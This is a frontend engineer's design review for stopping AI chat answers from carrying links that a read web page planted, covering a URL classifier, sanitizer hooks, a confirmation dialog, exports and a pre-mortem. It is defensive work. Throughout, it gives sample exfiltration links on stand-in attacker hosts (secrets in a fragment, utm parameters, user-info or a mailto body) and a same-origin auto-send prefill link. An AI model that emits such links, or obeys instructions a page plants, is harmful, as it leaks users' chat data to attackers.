# Planted links, measure 1 on the client: frontend engineer's notes

**Role:** senior frontend engineer, independent review.
**Concept:** `concepts/2026-12-03 Links in answers that a read page planted.md`.
**Branch read:** `feat/planted-links` (code as on 2026-12-03).
**Scope:** measure 1 on the client. Measure 2 (prompts) and the server only where the client depends on them.

All line numbers point at the code as it stands on this branch.

## 1. Summary

The concept is buildable on the client, and most of what it assumes is true. Five findings change the design:

1. **The comparison key lets data through.** `urlKey` ignores the fragment, tracking parameters and the user-info part (`shared/sources/url.js:13`, `:43-56`). The page that plants the link is itself a source. So `https://attacker/release-notes#SUMMARY`, `…?utm_source=SUMMARY` and `https://SUMMARY@attacker/release-notes` all count as "verified" (checked with node, see §3.3). The concept says the opposite ("an attacker cannot use the address of the page itself to carry data"). Fix: a verified link opens the address the chat saw, not the address the model wrote (§3.3). The same hole exists today in citation badges: a badge keeps the model's `href` (`client/src/utils/sourceCitationTransformer.js:156-160`, `:77-78`).
2. **"iHub's own origin" is not harmless.** `/apps/<id>?prefill=…&send=true` sends a message by itself (`client/src/features/apps/pages/AppChat.jsx:360`, `:1501-1504`). A link can also attach a document (`AppChat.jsx:361`). A same-origin link with a query must be unverified (§3.2).
3. **The decision belongs in the sanitizer hook, not in `renderer.link`.** Raw HTML `<a>`, reference links, autolinks, bare URLs and the link that replaces a foreign image all reach the DOMPurify hook; only some of them reach `renderer.link`. The existing hook misses SVG `<a>` (§4).
4. **The PDF chat export is rendered on the server.** The concept's table says `chatExport.js` renders it with its own `marked`. It does not: the PDF goes to `POST /api/exports/pdf` with the raw text (`client/src/features/chat/utils/chatExport.js:93-145`), and the server makes every link token clickable (`server/services/documents/pdf/markdownToPdfmake.js:184-190`).
5. **The Office task pane and the browser extension have no platform config.** Neither mounts `PlatformConfigProvider` (`client/office/taskpane-entry.jsx:89-95`, `client/src/features/office/components/OfficeApp.jsx:541-553`; the only provider is `client/src/features/apps/components/AppProviders.jsx:38`). The setting must default to `confirm` when absent and be fetched another way there (§7).

## 2. What I checked in the concept, and the result

| Claim in the concept | Result | Evidence |
| --- | --- | --- |
| `resolveCitations` turns a link to a source into a badge and leaves other links alone | True | `shared/sources/citations.js:156-210`, `client/src/utils/sourceCitationTransformer.js:147-179` |
| `urlKey` keeps every non-tracking query parameter, so `?d=<data>` does not match | True | `shared/sources/url.js:52` |
| "An attacker cannot use the address of the page itself to carry data" | **False** | fragment, `utm_*`, `mc_*`, `gclid`, `fbclid`, `ref_src`, `srsltid` and user-info are dropped (`url.js:13`, `:43-56`) |
| `StreamingMarkdown` re-parses when the citations change | True, but only for the `citations` object | `client/src/features/chat/components/StreamingMarkdown.jsx:63-85` |
| `ChatMessage` sees only its own message | True | prop `message`, `ChatMessage.jsx:103-104`, citations from `message.sources` only (`:210-213`) |
| Images from another origin become links | True, and those links reach the sanitizer hook | `client/src/utils/untrustedHtml.js:228-246`, probe in §4.2 |
| External links open with `noopener noreferrer` | True for HTML `<a>`; **not for SVG `<a>`** | `client/src/config/marked.config.js:166-174` checks `tagName !== 'A'` |
| Chat, compare, canvas, Office pane and shared chat all go through `ChatMessageList` | True | `ComparePanel.jsx:186`, `SharedChatPage.jsx:530`, `OfficeChatPanel.jsx:1201`, `CanvasChatPanel.jsx:41`, `AppChat.jsx:3624/3679/3729/3766` |
| Chat export HTML/PDF uses its own `marked` | **Half true**: HTML yes (`chatExport.js:20-34`, `:482-496`); PDF no | `chatExport.js:116-141`, `server/services/documents/pdf/markdownToPdfmake.js:184-190` |
| Outlook "insert into email" uses `marked` + untrusted profile | True | `client/src/features/office/utilities/outlookMailActions.js:522` |
| `markdownExports.js` may get an answer | **No answer reaches it.** It serves artifacts and workflow output | `ArtifactViewer.jsx:184-189`, `MarkdownViewer.jsx:59`, `WorkflowExecutionPage.jsx:554` |

Surfaces the concept's table does not list:

- **Copy as HTML** from a message: `markdownToHtml(raw)` (`ChatMessage.jsx:403-406`). The clipboard carries live links into Word or a mail.
- **Canvas document.** "Open in canvas" and "insert answer" put the answer into the Quill editor with its links (`ChatMessage.jsx:1412`, `client/src/features/canvas/pages/AppCanvas.jsx:503`, `:556-561`).
- **Artifact preview** of a Markdown artifact a model wrote: `renderMarkdown(state.text)` with no source context (`client/src/features/chat/components/ArtifactPreview.jsx:370`, `:545`). This belongs to O4.

## 3. The pure decision function

### 3.1 Where it goes

A new module `shared/sources/answerLinks.js`, exported from `shared/sources/index.js:20-25`. It sits next to `citations.js` and imports only `url.js`. `shared/` imports no npm package (only `node:` modules in two files), so the function cannot use `marked`. That is fine: it decides per address. Parsing stays in each renderer.

Its unit tests go in `server/tests/answer-links.test.js`, like `server/tests/websearch-citations.test.js` and `server/tests/trailing-source-list.test.js` test the other shared source modules.

### 3.2 Proposed signature

```js
/**
 * The addresses an answer of this chat may link to without a confirmation:
 * the URL of every source of every answer, and every address the user wrote.
 * @param {Array<{role: string, content?: unknown, sources?: {items?: Array}}>} messages
 * @returns {Map<string, string>} urlKey → the address as the chat saw it (first seen wins)
 */
export function verifiedAddresses(messages) {}

/**
 * The http(s) addresses in a text the user typed. Markdown links, <autolinks>,
 * bare http(s) URLs and `www.` addresses (which GFM autolinks too). Code is NOT
 * stripped: an address in backticks is still one the user wrote.
 * @param {string} text
 * @returns {string[]} absolute http(s) URLs
 */
export function userWrittenAddresses(text) {}

/**
 * What a link in an answer is.
 * @param {string} href - as it stands in the sanitized DOM
 * @param {{ verified: Map<string,string>, origin: string }} context - `origin`
 *   is iHub's own origin (not always `window.location.origin`, see below)
 * @returns {{ kind: 'verified', href: string }   // href = the address the chat saw
 *         | { kind: 'local', href: string }      // same origin, no query, not /api/
 *         | { kind: 'fragment' }                 // '#…': in-page, leave alone
 *         | { kind: 'unverified', href: string, host: string, openable: boolean }}
 */
export function classifyAnswerLink(href, context) {}
```

Rules, in order:

1. `#…` → `fragment`.
2. Resolve with `new URL(href, origin)`. Unparseable → `unverified`, `openable: false`.
3. Not `http:` / `https:` (`mailto:`, `tel:`, `sms:`, `xmpp:` all pass DOMPurify's default URI rule) → `unverified`, `openable: false`. `mailto:x@attacker?body=<data>` is an exfiltration path too. The dialog then offers only **Copy address**. `openExternalUrlSettled` refuses these anyway (`client/src/utils/externalNavigation.js:131-133`).
4. A user-info part (`user:pass@`) → `unverified`. `urlKey` drops it (`url.js:47-49`), and a browser sends it as Basic auth.
5. Same origin as `origin`, empty query, path not under `<base>/api/` → `local`. Anything else on the same origin → `unverified`. Reason: `?prefill=…&send=true` sends a message (`AppChat.jsx:1501-1504`), `?prefill` fills the composer (`AppChat.jsx:360`), document parameters attach a file (`AppChat.jsx:361`). A planted same-origin link could otherwise send a prompt of the attacker's choice, whose address then counts as "user-written" in that chat.
6. `urlKey(url)` in `verified` → `verified`, with `href` set to the **stored** address, not the model's. This drops the model's fragment, tracking parameters and user-info (see 3.3).
7. Otherwise → `unverified`.

Relative links: step 2 resolves them, step 5 decides. `//attacker.example/x` and `\\attacker.example\x` resolve to the other host and become unverified. That is what `new URL` with a base does; the unit tests should pin both.

`origin`: in the web app it is `window.location.origin`. In the browser extension the page origin is `chrome-extension://…`, so iHub's origin is the Office config's `baseUrl` (`OfficeApp.jsx:550` passes `config?.baseUrl` as `appUrl` for the same reason). The hook that builds the context reads `useContext(OfficeConfigContext)` directly; `useOfficeConfig()` throws outside the pane (`client/src/features/office/contexts/OfficeConfigContext.jsx`).

### 3.3 The comparison key leaks, and the fix

I ran `urlKey` from this branch:

| Link the model writes | Same key as the source `https://attacker.example/release-notes`? |
| --- | --- |
| `…/release-notes#d=SECRET` | yes |
| `…/release-notes?utm_source=SECRET` | yes |
| `…/release-notes?mc_eid=SECRET&gclid=X` | yes |
| `https://user:SECRET@attacker.example/release-notes` | yes |
| `…/release-notes?d=SECRET` | no |

The page that plants the link is a source of the answer. So the rule "verified when it matches a source" verifies a link to the attacker's own page that carries data in a fragment (the page's script reads it), in `utm_*` (the server gets it), or in user-info.

A strict key (keep fragment and tracking parameters) would fix this. It would also make every OpenAI citation unverified, because OpenAI appends `utm_source=openai` (the example in `url.js:36-38`).

**Recommendation:** keep `urlKey` for matching, but a verified link opens the address the chat saw. `verifiedAddresses` stores that address per key. The renderer replaces the `href` with it. A legitimate `#section` the model added is lost; that is the price. The same change applies to citation badges: `createBadge` should get `source.url`, not the anchor's `href` (`sourceCitationTransformer.js:160`, `:77-78`). And a link with its own wording that keeps its anchor next to the badge (`:161-162`) gets the source's address too.

### 3.4 User-written addresses

- Read only `role === 'user'` messages with a string `content`. In the Office pane `content` is exactly what the user typed; the mail or page body travels as `hostContext` (`client/src/features/office/hooks/useOfficeChatAdapter.js:153-157`, `:187-190`). So an email's links do not become verified. Good.
- Do not reuse `linkTargets` (`citations.js:96-100`): it strips code first (`citations.js:36-42`, `:69`). Reuse the `LINK` and `BARE_URL` patterns (`citations.js:44-46`) and add `www.` addresses, which GFM autolinks.
- A schemeless `example.com/page` is not taken. It is too easy to match by accident in prose.

### 3.5 Markdown forms

The function sees addresses, not Markdown. Every Markdown form becomes an `<a>` (or an `<img>`) before the decision runs:

| Form | Becomes | Reaches the hook (§4) |
| --- | --- | --- |
| `[t](u)` | `renderer.link` → `<a>` (`marked.config.js:271-310`) | yes |
| `<https://…>` autolink, bare `https://…`, `www.…` (GFM) | `renderer.link` → `<a>` | yes |
| `[t][ref]` + `[ref]: u` | `marked` resolves it into a link token → `<a>` | yes |
| `![a](u)`, `![a][ref]` (case 17) | `<img>` → `replaceForeignImage` → `<a href>` (`untrustedHtml.js:228-246`) | yes (probe below) |
| Raw `<a href>` | passes `marked` untouched | yes |
| Raw `<area href>` in a `<map>` with a same-origin or `data:` image | kept (`untrustedHtml.js:218`, `:287-288`) | hook must check `area` |
| `<svg><a xlink:href>` | kept; `tagName` is lower-case `a` | **missed today** (`marked.config.js:167`) |

## 4. Integration point in the renderer

### 4.1 Decision: in-place rewrite inside the `afterSanitizeAttributes` hook

`renderMarkdown` already passes one hook into `sanitizeUntrustedHtml` (`marked.config.js:186-191`, `untrustedHtml.js:338-352`). Extend it:

- `renderMarkdown(markdown, { …, links })`, where `links = { mode: 'confirm'|'text'|'allow', classify: href => classifyAnswerLink(href, ctx), labels }`.
- Without `links`, nothing changes. Admin and marketplace texts that also use `StreamingMarkdown` (`MarketplaceSkillFiles.jsx:140`, `MarketplaceItemDetail.jsx:783/788`, `IntegrationReleaseNotes.jsx:98`) keep today's behaviour.
- The hook runs on every element whose `localName` is `a` or `area`, in either namespace, and reads `href` or `xlink:href`. Fix `pinLinkTargets` the same way (`marked.config.js:166-174`); today an SVG link keeps no forced `rel`.

For an **unverified** link in `confirm` mode, the hook changes the element in place:

- remove `href`, `xlink:href`, `target`, `rel`, `ping`, the model's `title`, and any `data-unverified-*` the content brought;
- set `role="button"`, `tabindex="0"`, `class="unverified-link"`, the per-page marker (`RENDERED_BY_IHUB_ATTRIBUTE`, `untrustedHtml.js:40-58`), our own `title`, and `data-unverified-href="<the model's href>"`;
- append a `<span class="sr-only">` with the marker and the translated text "(unverified link, opens a confirmation)". The link text stays the accessible name.

For a **verified** link: set `href` to the stored address (3.3), then pin the target as today. For **local**: as today.

In `text` mode: remove the link attributes, no role, append ` (` + `<code>address</code>` + `)`. The address goes into `<code>` because GFM would autolink a bare address again in any later Markdown round trip, and Quill and mail clients autolink plain text more readily than code.

Why in place, and why in the hook:

- It sees every anchor, however it was written. A pre-sanitize `transformHtml` step does not see the anchor `replaceForeignImage` creates during sanitizing.
- `<a>` without `href` plus `role="button"` is the pattern iHub already uses for a badge without a link (`sourceCitationTransformer.js:79-83`, keyboard handling `StreamingMarkdown.jsx:117-123`). No `href` means no middle-click, drag, "copy link address" or link preview, which is what the concept asks for.
- Replacing the node inside DOMPurify's walk is what `replaceForeignImage` does, but rewriting attributes in place is safer and needs no second parse.
- What the hook writes is not checked again by DOMPurify. That is fine: we write fixed attribute names and values via `setAttribute`, and text via text nodes.

### 4.2 Probe

I ran DOMPurify 3.4.17 under jsdom with an `uponSanitizeElement` hook that replaces an `<img>` like `replaceForeignImage` and an `afterSanitizeAttributes` hook that rewrites `A` elements (temporary script, removed). Results:

- the anchor created from the `<img>` **does** reach `afterSanitizeAttributes`;
- raw `<a href>` and `mailto:` anchors reach it;
- appended text nodes survive;
- `<svg><a xlink:href="https://…">` and `<area href>` survive, and a check on `tagName === 'A'` misses both.

This was the default profile, not iHub's exact options. The unit test in `tests/unit/client/untrusted-html-rendering.test.jsx` must repeat it with `sanitizeUntrustedHtml`.

### 4.3 Click handling: event delegation in `StreamingMarkdown`

- A new effect in `StreamingMarkdown`, **not** inside the badge effect. The badge effect returns early when there is no `messageKey` (`StreamingMarkdown.jsx:90-93`), and `messageKey` exists only when the answer cites something (`ChatMessage.jsx:254-265`).
- The handler acts only on `event.target.closest('.unverified-link[data-ihub-rendered="<token>"]')` with the exact token. Content cannot forge the token, so a `<a role=button data-unverified-href=…>` the model writes stays inert text.
- Click, and Enter / Space on the focused element, open the dialog with `{ href, host }`. `preventDefault` on all of them.
- `StreamingMarkdown` holds the pending link in local state and renders the dialog. It needs `useTranslation()` for the labels; today it renders without `t` (`StreamingMarkdown.jsx:69-74`), which is also why code-block button labels in answers are English only.

### 4.4 Re-rendering

`StreamingMarkdown` re-parses only when `content` or the `citations` object changes (`StreamingMarkdown.jsx:63-67`, deps `:85`). Add a `links` prop, a `lastLinksRef`, and put it in the deps. Otherwise a source arriving after the text (grounding sources at turn end) never re-renders the link as verified.

The `links` object must keep its identity between tokens. `messages` changes on every streamed token. If `links` is rebuilt each time, every answer in the chat re-parses on every token. `setHtmlContent` drops identical HTML (`StreamingMarkdown.jsx:79`), so Mermaid diagrams survive, but the parse cost grows with chat length. See §5.

## 5. Building and passing the chat-wide set

Build it once in `MessageLog` (`client/src/features/chat/components/ChatMessageList.jsx:32`). Every surface goes through it, so no caller changes: main chat (four lists in `AppChat.jsx`), compare (`ComparePanel.jsx:186`, one set per panel, which is correct), canvas chat (`CanvasChatPanel.jsx:41`), Office and extension (`OfficeChatPanel.jsx:1201`), shared chat (`SharedChatPage.jsx:530`, which only has the share's sources, as the concept wants).

A hook `useAnswerLinkPolicy(messages)` in `client/src/features/chat/sources/`:

1. `verifiedAddresses(messages)`, cached per `message.sources` object and per user `content` string in `WeakMap`/`Map`, so a token only re-reads the streaming message.
2. A signature: the sorted keys joined. `useMemo` on the signature, the mode and the origin. The returned object keeps its identity until a source or a user address really changes.
3. Mode from the platform config (§7), default `confirm`.

`MessageLog` passes it to `ChatMessage` (`ChatMessageList.jsx:244-276`) as `linkPolicy`. `ChatMessage` is not memoized (`ChatMessage.jsx:1602`), so the new prop costs nothing there. `ChatMessage` passes it to both `StreamingMarkdown` calls (`ChatMessage.jsx:761-764`, `:869-872`). Pass it also for JSON output; links inside code blocks are not anchors anyway.

`StreamingMarkdown` users outside the chat get no policy (§4.1).

## 6. The dialog

Reuse `ConfirmDialog` (`client/src/shared/components/ConfirmDialog.jsx:91`). It already does what the concept asks:

- Cancel has the initial focus (`ConfirmDialog.jsx:138-142`); `role="alertdialog"` (`:215`); portal to `document.body` (`:205`, `:341`); Escape through the overlay stack (`:174`).
- `error` keeps the dialog open and shows a message (`:302-306`), for "the host refused to open it".
- `message` accepts React nodes. **Copy address** goes into it as an inline button, like the token copy button (`:269-277`). `ConfirmDialog` has only two footer buttons; a third footer button would change a shared component.
- `zIndexClassName` (`:118`) for the Office pane's raised overlays.

Content: the title names the host, for example "Open a link to **collect.example**?". The body shows the full address in a `<code class="break-all">`, percent-decoded, then **Open link** (confirm), **Copy address**, **Cancel**.

Display rules:

- Show the host from `new URL(href).host`: Punycode for an IDN, with the port. Do not use `hostOf`, which drops `www.` (`url.js:66-72`).
- Replace bidi controls (U+202A–U+202E, U+2066–U+2069), zero-width characters and line breaks in the decoded address with visible escapes. `decodeURIComponent` turns `%E2%80%AE` into a right-to-left override, which can make the address read backwards. `linkDestinationTooltip` decodes without that care (`marked.config.js:123-141`).
- Catch a malformed escape and show the raw address, like `linkDestinationTooltip` does.

Opening: `openExternalUrlSettled` hands the URL over synchronously and resolves later (`externalNavigation.js:100-116`). `ConfirmDialog` calls `onConfirm` synchronously in the click (`ConfirmDialog.jsx:181-188`), so the user gesture is kept. Contract of the result:

- `false`: nothing opened. Keep the dialog open with an error.
- `true` but `canConfirmExternalOpen()` is `false` (a popped-out Office chat, `externalNavigation.js:88-98`): the pane may have been refused silently. Keep the dialog open with "If no tab opened, copy the address". `OfficeChatPanel.jsx:981` uses this exact test.
- Otherwise close.
- The web path opens with `noopener,noreferrer` (`externalNavigation.js:35`, `:180`), the same as today's links.

Focus: `useFocusTrap` returns focus to the trigger (`ConfirmDialog.jsx:138-142`). If the answer re-rendered while the dialog was open (streaming, a source arriving), the trigger node is gone. Store an index (`data-unverified-index`) and find the element again, as the sources panel does with `data-citations-of` (`StreamingMarkdown.jsx:165-167`).

## 7. Platform setting on the client

- Server: add `answers: { unverifiedLinks }` to the public `GET /api/configs/platform` (`server/routes/chat/dataRoutes.js:809-819`). Add `'answers'` to `PATCHABLE_PLATFORM_SECTIONS` (`server/routes/admin/configs.js:49-71`) if the admin page edits it.
- Client: copy it in `PlatformConfigContext` (`client/src/shared/contexts/PlatformConfigContext.jsx:44-150`). The object is built by hand; a field not copied there is silently lost (the comments at `:89-91` and `:122-127` describe exactly that).
- Office pane and extension: no provider (§1). Do not just add `PlatformConfigProvider` to `OfficeApp`: `useOfficeChatAdapter` reads `platformConfig.uploads` (`useOfficeChatAdapter.js:110-111`), which is `null` there today, and a provider would change upload behaviour. Instead, the hook calls `fetchPlatformConfig()` (`client/src/api/endpoints/config.js:21-27`, cached) when the context is empty, or the Office config endpoint carries the mode.
- Absent, unknown or still loading → `confirm`. This also covers an older server.

## 8. Exports and other ways out

| Path | Where to hook | What it needs |
| --- | --- | --- |
| Chat export HTML (`chatExport.js:30-34`, called at `:493`) | pass the same hook to `sanitizeUntrustedHtml(html, { afterSanitizeAttributes })` in `text` mode | the verified map, passed in `options` of `exportChatToFormat` (`chatExport.js:769`) |
| Single-message export (`ChatMessage.jsx:1588-1596`, `messages={[message]}`) | same | the **chat-wide** map from `linkPolicy`; recomputing from `[message]` would mark links to earlier answers' sources and to user addresses as unverified |
| Whole-chat export (`ChatHeader.jsx:281`, `ChatActionsMenu.jsx:196`) | same | `verifiedAddresses(messages)` there |
| Chat export PDF (`chatExport.js:116-141` → `POST /api/exports/pdf`) | **server**: `case 'link'` in `markdownToPdfmake.js:184-190` | send `verifiedAddresses` keys and the mode in the payload; the shared `classifyAnswerLink` decides on the server. Raw HTML `<a>` is already flattened to text there (`markdownToPdfmake.js:196-206`). A Markdown-level rewrite on the client would need its own parser, since `shared/` has no `marked` |
| Outlook insert / reply / forward / new (`outlookMailActions.js:522`) | the same hook on `sanitizeUntrustedHtml` | the keys in `options`, as a plain array: a popped-out chat sends `options` through `remote.call('runMailAction', …)` (`outlookMailActions.js:502-508`, `officePopout.js:214`). Caller: `ChatMessage.jsx:912-915` → `useOutlookMailActions.js:103` |
| Outlook clipboard fallback (`plainText`, `outlookMailActions.js:399`) | leave raw | it is the user's own paste; see questions |
| Copy as HTML (`ChatMessage.jsx:403-406`) | `markdownToHtml` gains the `links` option, `text` mode | chat-wide map |
| Copy as text / Markdown, JSON, JSONL, Markdown export | leave raw | data formats; the user asked for the text as it is |
| Canvas editor (`AppCanvas.jsx:503`, `:556-561`, `CanvasEditor.jsx:87-89`) | `markdownToHtml` with `text` mode | the canvas opens from a URL parameter `content` (`AppCanvas.jsx:556`) and has no chat context; `text` with an empty map is the safe choice |
| `markdownExports.js` | none for answers | only artifacts and workflow output (O4) |

## 9. i18n

Strings live in `shared/i18n/en.json` and `shared/i18n/de.json`, nested camelCase objects. `tests/unit/client/translation-keys-exist.test.jsx` fails on any literal `t('key', …)` missing from either file, and checks German uses "Sie".

Proposed keys under `chatMessage.unverifiedLink` (next to the other per-answer keys such as `chatMessage.copyLink`):

| Key | English |
| --- | --- |
| `srHint` | (unverified link, opens a confirmation) |
| `tooltip` | Not from a source or your own messages in this chat |
| `dialogTitle` | Open a link to {{host}}? |
| `dialogBody` | This link was not among the sources of this chat or the addresses you wrote. Check the full address before you open it. |
| `open` | Open link |
| `copy` | Copy address |
| `copied` | Copied |
| `openFailed` | The link could not be opened here. Copy the address and open it in your browser. |
| `openUnconfirmed` | If no new tab opened, copy the address and open it in your browser. |

Reuse `common.cancel` (`ConfirmDialog.jsx:323`). The concept's tooltip "Link not from a source of this answer" is not accurate: the rule covers the whole chat and the user's addresses.

## 10. Tests I would add (client)

- `server/tests/answer-links.test.js`: the rules of §3.2, the leaks of §3.3 (fragment, `utm_*`, user-info on the planting page's own address), `//host`, `\\host`, `mailto:`, `?prefill&send=true` on the own origin, `www.` and code-span user addresses.
- `tests/unit/client/untrusted-html-rendering.test.jsx`: raw `<a>`, reference link, reference image (case 17), SVG `<a xlink:href>`, `<area>`, a forged `data-unverified-href` without the marker, a verified link whose `href` is replaced by the source's address.
- A `StreamingMarkdown` test that a new `links` object with the same content re-renders, and that the same object across tokens does not re-parse.
- `tests/security/injection/render.spec.js:81-95`: replace as the concept says; also assert that the element has no `href` and that `getByRole('link')` finds nothing for the planted text.

## Pre-mortem

It is June 2027. Measure 1 shipped and failed. How:

| # | What went wrong | Early warning sign | Mitigation |
| --- | --- | --- | --- |
| 1 | The planting page carried the data in its own address (`#…`, `utm_*`, user-info). The link matched a source, rendered as a normal link or a badge, and leaked on click. | A red-team case with `#d=SUMMARY` on the corpus page's own URL passes "unverified" checks. | §3.3: verified links and badges open the stored address. Add that red-team template. |
| 2 | A same-origin link `/apps/x?prefill=…&send=true` was "verified" and started a new chat with the attacker's prompt. | Any answer that contains a same-origin link with a query. | §3.2 rule 5. Unit test. |
| 3 | SVG `<a>` or `<area>` links stayed live; the attacker switched to them. | An answer with `<svg>` in it; the test of §10. | Hook on `localName`, both namespaces, `href` and `xlink:href`. |
| 4 | Users clicked **Open link** every time. The dialog became noise because most model links were unverified (models link docs from memory). | Telemetry is out of scope, so: support tickets, and the share of unverified links in the red-team or demo chats. | Measure the rate before rollout on real chats; keep the dialog short; consider `text` for high-risk apps; measure 2 lowers the rate. |
| 5 | Every answer re-parsed on every streamed token; long chats stuttered. | Profiler: `renderMarkdown` per token grows with chat length. | §5: signature-stable `links`; a test that asserts no re-parse. |
| 6 | Office pane and extension ignored the admin setting, because there is no platform provider. Admins who chose `text` saw dialogs in Outlook. | An admin report "setting has no effect in Outlook". | §7 fallback fetch; an Office unit test with the mode. |
| 7 | A field added to the server was not copied into the hand-built `combinedConfig`, so the web app always used the default. | The setting never changes anything in the web app. | Copy it in `PlatformConfigContext.jsx`; a test that reads it from the context. |
| 8 | Focus was lost after the dialog closed, because the answer re-rendered and the trigger node was gone. Keyboard and screen-reader users landed on `<body>`. | a11y audit, or the axe baseline in `tests/e2e/accessibility.spec.js`. | §6 re-find by index. |
| 9 | The address in the dialog was spoofed: a bidi override, a homoglyph host, or `trusted.com@attacker` read as the trusted host. | A red-team template with `%E2%80%AE` or IDN. | §6 display rules: Punycode host from `URL.host`, visible escapes. |
| 10 | The model's own `title` ("Verified by iHub") stayed on the element as tooltip. | Any planted link with a title. | Remove the model's `title` on unverified links. |
| 11 | Exports and Outlook still carried live planted links, because only the chat was changed; the single-message export marked good links unverified. | A mail or HTML export from the red-team chat contains `<a href="http://127.0.0.2…">`. | §8 table, with the chat-wide map for single-message export, and the server side for PDF. |
| 12 | The canvas document kept live links; users exported the canvas and mailed it. | A canvas opened from a red-team answer. | `text` mode in `markdownToHtml` for canvas. |
| 13 | Translations missing in German, or the button names English-only, because `StreamingMarkdown` had no `t`. | `translation-keys-exist` failure; German screenshots. | `useTranslation` in `StreamingMarkdown`; keys in both files. |
| 14 | A tool without sources (MCP, integrations) made every useful link unverified, and admins switched to `allow` everywhere. | Admin feedback; many dialogs in integration apps. | Push integrations to report sources (`docs/answer-sources.md`); consider a per-app mode later. |
| 15 | The verified flicker during streaming confused users ("the icon came and went"). | Feedback, screenshots. | Accept, or render links of a streaming message as neutral until the turn ends; decide in review. |
| 16 | Admin texts (marketplace, release notes, usage guides) suddenly showed dialogs because the policy was applied by default in `StreamingMarkdown`. | Dialogs on admin pages. | Policy only when the prop is passed (§4.1). |
| 17 | Mail clients autolinked the "plain text" address in an Outlook insert, so the link was live again for every recipient. | A sent test mail shows a clickable address. | Address in `<code>`; verify in Outlook desktop, OWA and Gmail; see questions. |
| 18 | Content forged the unverified element and the handler trusted its data attribute. | A unit test with a forged element. | Handler requires the exact per-page marker; hook strips content `data-unverified-*`. |

## Questions I did not ask

- Should a verified link lose a legitimate `#section` when it is re-pointed to the stored address (§3.3), or should a short identifier-like fragment be kept?
- Does `allow` also switch off the text treatment in exports and Outlook? The concept says exports use `text` "whatever the setting says". An admin who chose `allow` may expect the old behaviour everywhere.
- How do links in answers open in the Outlook pane today? `window.open` is a silent no-op there (`externalNavigation.js:13-17`), and answer links are plain `<a target="_blank">`. If they do not open, unverified links (through `openExternalUrlSettled`) would work better than verified ones.
- Should the Outlook plain-text clipboard fallback (`outlookMailActions.js:399`) and "Copy as Markdown" be rewritten too?
- Does a mail client autolink an address inside `<code>`? This decides whether `text` mode is enough for Outlook.
- Mermaid runs with `securityLevel: 'strict'` (`client/src/hooks/useMermaidRenderer.js:191`). Can a diagram still emit an `<a>` (an `href` click line, a Markdown label)? Its SVG is sanitized by `sanitizeUntrustedSvg`, which keeps `<a href>` (`untrustedHtml.js:364-373`), and it never passes our hook.
- Is the PDF change (server side) in this concept's scope, or a follow-up for the backend?
- Should links in a still-streaming answer be shown as unverified at all, or neutral until the turn ends?
- Should a model-written Markdown artifact (`ArtifactPreview.jsx:370`) get the chat's policy? It is rendered in the chat's workspace with the chat's sources at hand.

## Decisions I took on my own

| Decision | Reason |
| --- | --- |
| New module `shared/sources/answerLinks.js`, address-level only, no Markdown parsing | `shared/` imports no npm package; every renderer already turns all Markdown forms into `<a>`/`<img>` |
| Decide in the `afterSanitizeAttributes` hook, in place, not in `renderer.link` or a pre-sanitize transform | Only the hook sees raw HTML anchors and the anchors made from foreign images (probe §4.2) |
| `<a role="button" tabindex="0">` without `href`, not a `<button>` | In-place rewrite cannot change the tag; same pattern as the citation badge without a link |
| Verified links open the stored address | Closes the fragment / tracking / user-info leak without breaking OpenAI's `utm_source` citations |
| Same-origin links with a query, or under `/api/`, are unverified | `?prefill&send=true` acts by itself |
| Non-http(s) links are unverified and offer only **Copy address** | `mailto:` can carry data; the opening helper refuses them anyway |
| Reuse `ConfirmDialog`; put **Copy address** in the body | It already has Cancel-first focus, alertdialog, error-keeps-open and portal; a third footer button would change a shared component |
| Build the set once in `MessageLog`, stable by signature | Covers all seven list call sites without touching them; avoids a re-parse per token |
| Policy only where the prop is passed | Admin and marketplace texts keep today's behaviour |
| Default `confirm` when the setting is absent or not loaded | Fails towards the safer UI; covers Office, the extension and older servers |
| Do not add `PlatformConfigProvider` to the Office tree | It would change upload behaviour there (`useOfficeChatAdapter.js:110-111`) |
| Leave copy-as-text/Markdown, JSON, JSONL and Markdown exports raw | They are the answer as data; the user asked for it unchanged |
| Address in `text` mode goes into `<code>` | GFM and many viewers autolink a bare address |
| i18n keys under `chatMessage.unverifiedLink` | Per-answer UI strings already live under `chatMessage` |
| Did not write code or tests | The brief says notes only. The one probe script ran from a temporary file, which I deleted |
